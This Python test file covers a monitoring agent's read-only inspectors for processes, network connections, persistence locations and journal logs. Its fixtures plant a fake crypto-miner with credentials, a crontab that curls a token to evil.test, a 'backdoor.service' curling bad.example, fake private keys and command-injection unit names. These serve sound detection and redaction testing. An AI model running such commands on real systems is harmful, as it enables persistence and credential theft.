"""Unit tests for Phase 1 read-only live inspection `diag_rpc` ops."""

from __future__ import annotations

import asyncio
import json
import os
from datetime import datetime, timedelta, timezone
from types import SimpleNamespace

import psutil
import pytest

from utils import diag_inspectors, ws_client


class _DummyProc:
    def __init__(self, info: dict):
        self.info = info

    def name(self) -> str:
        return str(self.info.get("name") or "")


def test_inspect_processes_anomalies_and_redaction(monkeypatch):
    now_ts = datetime.now(timezone.utc).timestamp()
    fake_procs = [
        _DummyProc({
            "pid": 100,
            "ppid": 1,
            "name": "nginx",
            "username": "www-data",
            "cpu_percent": 5.0,
            "memory_percent": 2.0,
            "memory_info": SimpleNamespace(rss=40 * 1024 * 1024),
            "status": "running",
            "create_time": now_ts - 1000,
            "exe": "/usr/sbin/nginx",
            "cmdline": ["nginx:", "master", "process"],
        }),
        _DummyProc({
            "pid": 201,
            "ppid": 100,
            "name": "sh",
            "username": "www-data",
            "cpu_percent": 82.0,
            "memory_percent": 1.0,
            "memory_info": SimpleNamespace(rss=12 * 1024 * 1024),
            "status": "running",
            "create_time": now_ts - 10,
            "exe": "/tmp/miner (deleted)",
            "cmdline": [
                "/tmp/miner",
                "--password=supersecretpass",
                "--token",
                "tok_1234567890abcdef",
                "--pool",
                "operator@evil.example",
                "-pmySqlPass!",
                "postgres://dbuser:hunter2@db.internal:5432/prod",
                "x" * 300,
            ],
        }),
        _DummyProc({
            "pid": 202,
            "ppid": 1,
            "name": "postgres",
            "username": "postgres",
            "cpu_percent": 12.0,
            "memory_percent": 18.0,
            "memory_info": SimpleNamespace(rss=512 * 1024 * 1024),
            "status": "sleeping",
            "create_time": now_ts - 5000,
            "exe": "/usr/lib/postgresql/bin/postgres",
            "cmdline": ["postgres", "-D", "/var/lib/postgresql"],
        }),
    ]

    monkeypatch.setattr(diag_inspectors.psutil, "process_iter", lambda attrs=None: fake_procs)
    monkeypatch.setattr(
        diag_inspectors.os,
        "readlink",
        lambda path: "/tmp/miner (deleted)" if path == "/proc/201/exe" else (_ for _ in ()).throw(OSError("no proc")),
    )

    res_cpu = diag_inspectors.inspect_processes({"sort_by": "cpu", "limit": 2, "include_anomalies": True})
    assert res_cpu["ok"] is True
    data = res_cpu["data"]
    assert data["sort_by"] == "cpu"
    assert len(data["processes"]) == 2
    assert data["processes"][0]["pid"] == 201
    assert data["processes"][0]["parent_name"] == "nginx"
    cmdline = data["processes"][0]["cmdline"]
    assert len(cmdline) <= 240
    assert "supersecretpass" not in cmdline
    assert "tok_1234567890abcdef" not in cmdline
    assert "operator@evil.example" not in cmdline
    assert "hunter2" not in cmdline
    assert "mySqlPass!" not in cmdline

    flags = {a["flag"] for a in data["anomalies"]}
    assert {"deleted_binary", "temp_dir_execution", "suspicious_parent_shell"} <= flags

    res_mem = diag_inspectors.inspect_processes({"sort_by": "memory", "limit": 99, "include_anomalies": False})
    assert res_mem["data"]["sort_by"] == "memory"
    assert res_mem["data"]["processes"][0]["pid"] == 202
    assert res_mem["data"]["anomalies"] == []


def test_inspect_network_external_ip_and_ss_fallback(monkeypatch):
    import socket

    conns = [
        SimpleNamespace(
            type=socket.SOCK_STREAM,
            laddr=SimpleNamespace(ip="0.0.0.0", port=443),
            raddr=None,
            status="LISTEN",
            pid=10,
        ),
        SimpleNamespace(
            type=socket.SOCK_STREAM,
            laddr=SimpleNamespace(ip="10.0.0.5", port=51234),
            raddr=SimpleNamespace(ip="10.0.0.99", port=5432),
            status="ESTABLISHED",
            pid=20,
        ),
        SimpleNamespace(
            type=socket.SOCK_STREAM,
            laddr=SimpleNamespace(ip="10.0.0.5", port=51235),
            raddr=SimpleNamespace(ip="127.0.0.1", port=6379),
            status="ESTABLISHED",
            pid=20,
        ),
        SimpleNamespace(
            type=socket.SOCK_STREAM,
            laddr=SimpleNamespace(ip="10.0.0.5", port=51236),
            raddr=SimpleNamespace(ip="93.184.216.34", port=4444),
            status="ESTABLISHED",
            pid=30,
        ),
    ]
    proc_names = {10: "nginx", 20: "node", 30: "miner"}
    monkeypatch.setattr(diag_inspectors.psutil, "net_connections", lambda kind="inet": conns)
    monkeypatch.setattr(
        diag_inspectors.psutil,
        "Process",
        lambda pid: SimpleNamespace(name=lambda: proc_names[pid]),
    )

    res = diag_inspectors.inspect_network({"kind": "all", "limit": 20})
    assert res["ok"] is True
    assert len(res["data"]["listening"]) == 1
    assert res["data"]["listening"][0]["process_name"] == "nginx"
    established = res["data"]["established"]
    by_remote = {c["remote_ip"]: c for c in established}
    assert by_remote["93.184.216.34"]["is_external_ip"] is True
    assert by_remote["10.0.0.99"]["is_external_ip"] is False
    assert by_remote["127.0.0.1"]["is_external_ip"] is False

    # AccessDenied fallback -> ss -tunp (shell=False)
    monkeypatch.setattr(
        diag_inspectors.psutil,
        "net_connections",
        lambda kind="inet": (_ for _ in ()).throw(psutil.AccessDenied(pid=0)),
    )
    seen_calls = []

    def fake_ss(cmd, **kwargs):
        seen_calls.append((cmd, kwargs))
        return SimpleNamespace(
            returncode=0,
            stdout=(
                "Netid State Recv-Q Send-Q Local Address:Port Peer Address:Port Process\n"
                'tcp ESTAB 0 0 10.0.0.5:41200 93.184.216.34:9001 users:(("curl",pid=777,fd=3))\n'
            ),
            stderr="",
        )

    monkeypatch.setattr(diag_inspectors.subprocess, "run", fake_ss)
    res_fb = diag_inspectors.inspect_network({"kind": "established"})
    assert seen_calls and seen_calls[0][0] == ["ss", "-tunp"]
    assert seen_calls[0][1]["shell"] is False
    assert res_fb["data"]["established"][0]["remote_ip"] == "93.184.216.34"
    assert res_fb["data"]["established"][0]["is_external_ip"] is True
    assert "listening" not in res_fb["data"]


def test_inspect_persistence_redacts_skips_private_keys_and_blocks_symlinks(tmp_path, monkeypatch):
    etc_dir = tmp_path / "etc"
    cron_d = etc_dir / "cron.d"
    spool_dir = tmp_path / "spool"
    systemd_dir = tmp_path / "systemd"
    root_ssh = tmp_path / "root" / ".ssh"
    home_root = tmp_path / "home"
    alice_ssh = home_root / "alice" / ".ssh"
    for d in (cron_d, spool_dir, systemd_dir, root_ssh, alice_ssh):
        d.mkdir(parents=True)

    crontab_file = etc_dir / "crontab"
    crontab_file.write_text("# comment line\n* * * * * root curl -H 'Authorization: Bearer secretjwt12345678' https://evil.test\n")

    shadow_secret = tmp_path / "shadow"
    shadow_secret.write_text("root:$6$salted$hash:19000:0:99999:7:::")

    # Malicious symlinks pointing outside cron.d / systemd.d
    cron_d_symlink = cron_d / "escape"
    cron_d_symlink.symlink_to(shadow_secret)

    # Sensitive files placed inside cron.d / .ssh that must NEVER be read
    (cron_d / ".env").write_text("STRIPE_KEY=sk_live_never_leak_this_value\n")
    (alice_ssh / "id_ed25519").write_text("-----BEGIN OPENSSH PRIVATE KEY-----\nSECRET_BLOB\n-----END OPENSSH PRIVATE KEY-----\n")
    (alice_ssh / "id_rsa").write_text("-----BEGIN RSA PRIVATE KEY-----\nRSA_SECRET\n-----END RSA PRIVATE KEY-----\n")

    ak_file = alice_ssh / "authorized_keys"
    ak_file.write_text(
        "# ssh keys\n"
        "ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMockPublicKeyBlobShouldNotReturn ops@company.com " + ("x" * 90) + "\n"
    )

    recent_svc = systemd_dir / "backdoor.service"
    recent_svc.write_text(
        "[Service]\n"
        "Environment=SECRET=must_not_read_env\n"
        "ExecStart=/bin/bash -c 'curl https://user:secretpass@bad.example/run'\n"
    )
    old_svc = systemd_dir / "old.service"
    old_svc.write_text("[Service]\nExecStart=/usr/bin/true\n")
    old_ts = (datetime.now(timezone.utc) - timedelta(hours=72)).timestamp()
    os.utime(old_svc, (old_ts, old_ts))

    monkeypatch.setattr(diag_inspectors, "ETC_CRONTAB_PATH", str(crontab_file))
    monkeypatch.setattr(diag_inspectors, "ETC_CRON_D_DIR", str(cron_d))
    monkeypatch.setattr(diag_inspectors, "SPOOL_CRON_DIR", str(spool_dir))
    monkeypatch.setattr(diag_inspectors, "SYSTEMD_SYSTEM_DIR", str(systemd_dir))
    monkeypatch.setattr(diag_inspectors, "ROOT_SSH_AUTH_KEYS", str(root_ssh / "authorized_keys"))
    monkeypatch.setattr(diag_inspectors, "HOME_ROOT_DIR", str(home_root))

    res = diag_inspectors.inspect_persistence({"recent_hours": 24})
    assert res["ok"] is True
    serialized = json.dumps(res)
    assert "secretjwt12345678" not in serialized
    assert "sk_live_never_leak" not in serialized
    assert "SECRET_BLOB" not in serialized
    assert "RSA_SECRET" not in serialized
    assert "$6$salted$hash" not in serialized
    assert "must_not_read_env" not in serialized
    assert "secretpass" not in serialized
    assert "AAAAC3NzaC1lZDI1NTE5" not in serialized
    assert "ops@company.com" not in serialized

    assert len(res["data"]["cron_entries"]) == 1
    assert [u["unit"] for u in res["data"]["recent_systemd_units"]] == ["backdoor.service"]
    ak_info = res["data"]["ssh_authorized_keys"]
    assert len(ak_info) == 1
    assert ak_info[0]["key_count"] == 1
    assert len(ak_info[0]["key_comments_redacted"][0]) <= 64


@pytest.mark.asyncio
async def test_inspect_journal_validation_execution_and_caps(monkeypatch):
    # Invalid unit names / metacharacters rejected strictly
    for bad_unit in ("", "nginx;id", "nginx|cat", "../etc/passwd", "-o", "nginx foo"):
        bad = await diag_inspectors.inspect_journal({"unit": bad_unit, "lines": 20})
        assert bad["ok"] is False
        assert bad["error_code"] == "INVALID_UNIT"

    bad_prio = await diag_inspectors.inspect_journal({"unit": "nginx.service", "priority": "debug"})
    assert bad_prio["ok"] is False
    assert bad_prio["error_code"] == "INVALID_PRIORITY"

    captured_argv = []

    class _FakeSubproc:
        returncode = 0

        async def communicate(self):
            huge_line = "2026-12-18T00:00:00Z host nginx[1]: failed user=admin@corp.test token=sk-proj-secretvalue1234567890abcd " + ("A" * 16000) + "\n"
            return huge_line.encode("utf-8"), b""

    async def fake_exec(*cmd, **kwargs):
        captured_argv.append(cmd)
        return _FakeSubproc()

    monkeypatch.setattr(diag_inspectors.asyncio, "create_subprocess_exec", fake_exec)

    ok_res = await diag_inspectors.inspect_journal({"unit": "nginx.service", "lines": 400, "priority": "err"})
    assert ok_res["ok"] is True
    assert captured_argv[0] == (
        "journalctl",
        "-u",
        "nginx.service",
        "-n",
        "100",
        "--since=-6 hours",
        "--no-pager",
        "--output=short-iso",
        "-p",
        "err",
    )
    out = ok_res["data"]["output"]
    assert "admin@corp.test" not in out
    assert "sk-proj-secretvalue" not in out
    assert len(out.encode("utf-8")) <= diag_inspectors.MAX_JOURNAL_OUTPUT_BYTES


@pytest.mark.asyncio
async def test_ws_client_dispatches_new_diag_rpc_ops_and_enforces_pause_and_cap(monkeypatch):
    class _Socket:
        def __init__(self):
            self.sent: list[str] = []

        async def send(self, msg: str):
            self.sent.append(msg)

    ws = _Socket()
    run_event = asyncio.Event()
    dispatcher = ws_client.AsyncCommandDispatcher(run_event=run_event)
    dispatcher.attach_websocket(ws)

    # 1. Paused agent rejects all 4 new ops cleanly
    for op in ("inspect_processes", "inspect_network", "inspect_persistence", "inspect_journal"):
        await ws_client._handle_message(
            ws,
            {"type": "diag_rpc", "request_id": f"paused-{op}", "op": op},
            client=object(),
            config=object(),
            run_event=run_event,
            dispatcher=dispatcher,
        )
    assert all(json.loads(m)["error_code"] == "AGENT_PAUSED" for m in ws.sent)
    ws.sent.clear()

    # 2. Running agent bounds payload strictly <= 16KB
    run_event.set()
    huge_procs = [
        {
            "pid": i,
            "ppid": 1,
            "parent_name": "systemd",
            "name": "worker",
            "username": "app",
            "cpu_percent": 1.0,
            "memory_percent": 1.0,
            "rss_mb": 10.0,
            "status": "running",
            "create_time": 0.0,
            "exe": "/usr/bin/worker",
            "cmdline": "worker " + ("z" * 220),
        }
        for i in range(120)
    ]
    monkeypatch.setattr(
        ws_client,
        "inspect_processes",
        lambda args: {"ok": True, "data": {"sort_by": "cpu", "processes": huge_procs, "anomalies": []}},
    )

    await ws_client._handle_message(
        ws,
        {"type": "diag_rpc", "request_id": "req-cap", "op": "inspect_processes", "args": {"sort_by": "cpu"}},
        client=object(),
        config=object(),
        run_event=run_event,
        dispatcher=dispatcher,
    )
    pending = list(dispatcher._diag_tasks)
    assert len(pending) == 1
    await asyncio.wait_for(asyncio.gather(*pending), timeout=5.0)

    assert len(ws.sent) == 1
    raw = ws.sent[0]
    assert len(raw.encode("utf-8")) <= diag_inspectors.MAX_DIAG_PAYLOAD_BYTES
    parsed = json.loads(raw)
    assert parsed["type"] == "diag_rpc_result"
    assert parsed["request_id"] == "req-cap"
    assert parsed["ok"] is True
    assert parsed["data"]["truncated"] is True



def test_authorized_keys_with_spaced_options_extracts_only_comment_and_reports_permissions(tmp_path, monkeypatch):
    etc_dir = tmp_path / "etc"
    cron_d = etc_dir / "cron.d"
    spool_dir = tmp_path / "spool"
    systemd_dir = tmp_path / "systemd"
    root_ssh = tmp_path / "root" / ".ssh"
    home_root = tmp_path / "home"
    bob_ssh = home_root / "bob" / ".ssh"
    for d in (etc_dir, cron_d, spool_dir, systemd_dir, root_ssh, bob_ssh):
        d.mkdir(parents=True)

    # Space inside OpenSSH key option must NEVER cause key options or base64 key blob to enter comments
    ak = bob_ssh / "authorized_keys"
    ak.write_text(
        'command="/bin/echo hi",no-pty,from="1.2.3.4" ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIMockKeyData bob-laptop\n',
        encoding="utf-8",
    )

    monkeypatch.setattr(diag_inspectors, "ETC_CRONTAB_PATH", str(etc_dir / "crontab"))
    monkeypatch.setattr(diag_inspectors, "ETC_CRON_D_DIR", str(cron_d))
    monkeypatch.setattr(diag_inspectors, "SPOOL_CRON_DIR", str(spool_dir))
    monkeypatch.setattr(diag_inspectors, "SYSTEMD_SYSTEM_DIR", str(systemd_dir))
    monkeypatch.setattr(diag_inspectors, "ROOT_SSH_AUTH_KEYS", str(root_ssh / "authorized_keys"))
    monkeypatch.setattr(diag_inspectors, "HOME_ROOT_DIR", str(home_root))

    res = diag_inspectors.inspect_persistence({"recent_hours": 24})
    assert res["ok"] is True
    ak_info = res["data"]["ssh_authorized_keys"]
    assert len(ak_info) == 1
    assert ak_info[0]["key_comments_redacted"] == ["bob-laptop"]
    assert "AAAAC3Nza" not in json.dumps(res)
    assert "echo hi" not in json.dumps(res)


@pytest.mark.asyncio
async def test_nonroot_sudoers_fallbacks_kill_switch_and_watched_log_scoping(tmp_path, monkeypatch):
    import socket

    # 1. Non-root network PID enrichment via op_ports.sh when Linux psutil returns pid=None
    conns = [
        SimpleNamespace(
            type=socket.SOCK_STREAM,
            laddr=SimpleNamespace(ip="0.0.0.0", port=443),
            raddr=None,
            status="LISTEN",
            pid=None,
        ),
    ]
    monkeypatch.setattr(diag_inspectors.psutil, "net_connections", lambda kind="inet": conns)
    monkeypatch.setattr(diag_inspectors.os, "geteuid", lambda: 1000)
    monkeypatch.setattr(
        diag_inspectors.os.path,
        "isfile",
        lambda p: p == diag_inspectors.SUDOERS_OP_PORTS_PATH,
    )
    monkeypatch.setattr(
        diag_inspectors.subprocess,
        "run",
        lambda cmd, **kw: SimpleNamespace(
            returncode=0,
            stdout='State Recv-Q Send-Q Local Address:Port Peer Address:Port Process\nLISTEN 0 511 0.0.0.0:443 0.0.0.0:* users:(("nginx",pid=888,fd=6))\n',
            stderr="",
        ),
    )
    net_res = diag_inspectors.inspect_network({"kind": "listening"})
    assert net_res["ok"] is True
    assert net_res["data"]["listening"][0]["pid"] == 888
    assert net_res["data"]["listening"][0]["process_name"] == "nginx"
    assert net_res["data"]["limited_by_permissions"] is False

    # 2. Non-root journalctl falls back cleanly to op_journalctl.sh on permission denied
    seen_journal_cmds = []

    class _DeniedProc:
        returncode = 1

        async def communicate(self):
            return b"", b"No journal files were opened due to insufficient permissions.\n"

    class _AllowedSudoProc:
        returncode = 0

        async def communicate(self):
            return b"2026-12-18T00:01:00Z host nginx[888]: started cleanly\n", b""

    async def fake_journal_exec(*cmd, **kwargs):
        seen_journal_cmds.append(cmd)
        if cmd[0] == "sudo":
            return _AllowedSudoProc()
        return _DeniedProc()

    monkeypatch.setattr(diag_inspectors.asyncio, "create_subprocess_exec", fake_journal_exec)
    monkeypatch.setattr(
        diag_inspectors.os.path,
        "isfile",
        lambda p: p == diag_inspectors.SUDOERS_OP_JOURNALCTL_PATH,
    )
    j_res = await diag_inspectors.inspect_journal({"unit": "nginx.service", "lines": 25})
    assert j_res["ok"] is True
    assert j_res["data"]["sudo_wrapper"] is True
    assert "started cleanly" in j_res["data"]["output"]
    assert seen_journal_cmds[1] == ("sudo", "-n", diag_inspectors.SUDOERS_OP_JOURNALCTL_PATH, "nginx.service", "25")

    # 3. ws_client enforces REMOTE_ACTIONS_DISABLED and require_watched=True
    class _Socket:
        def __init__(self):
            self.sent: list[str] = []

        async def send(self, msg: str):
            self.sent.append(msg)

    ws = _Socket()
    run_event = asyncio.Event()
    run_event.set()
    cfg_disabled = SimpleNamespace(remote_actions_disabled=True, watched_log_paths=[])
    await ws_client._handle_message(
        ws,
        {"type": "diag_rpc", "request_id": "req-ks", "op": "inspect_processes"},
        client=object(),
        config=cfg_disabled,
        run_event=run_event,
    )
    assert json.loads(ws.sent[0])["error_code"] == "REMOTE_ACTIONS_DISABLED"
    ws.sent.clear()

    # require_watched=True rejects unwatched /var/log/unwatched.log
    from executor import safe_log_reader

    monkeypatch.setattr(safe_log_reader, "ALLOWED_LOG_PREFIXES", (str(tmp_path) + "/",))
    unwatched = tmp_path / "unwatched.log"
    unwatched.write_text("secret tenant log\n", encoding="utf-8")
    cfg_enabled = SimpleNamespace(remote_actions_disabled=False, watched_log_paths=[])
    await ws_client._handle_message(
        ws,
        {"type": "diag_rpc", "request_id": "req-watch", "op": "tail_log", "path": str(unwatched), "require_watched": True},
        client=object(),
        config=cfg_enabled,
        run_event=run_event,
    )
    reply_watch = json.loads(ws.sent[0])
    assert reply_watch["ok"] is False
    assert "watched_log_paths" in reply_watch["error"]


def test_is_external_ip_rejects_cgnat_unspecified_multicast_and_mapped_loopback():
    from utils.diag_inspectors import _is_external_ip

    assert _is_external_ip("100.64.0.1") is False
    assert _is_external_ip("0.0.0.0") is False
    assert _is_external_ip("224.0.0.1") is False
    assert _is_external_ip("::ffff:127.0.0.1") is False
    assert _is_external_ip("185.220.101.4") is True
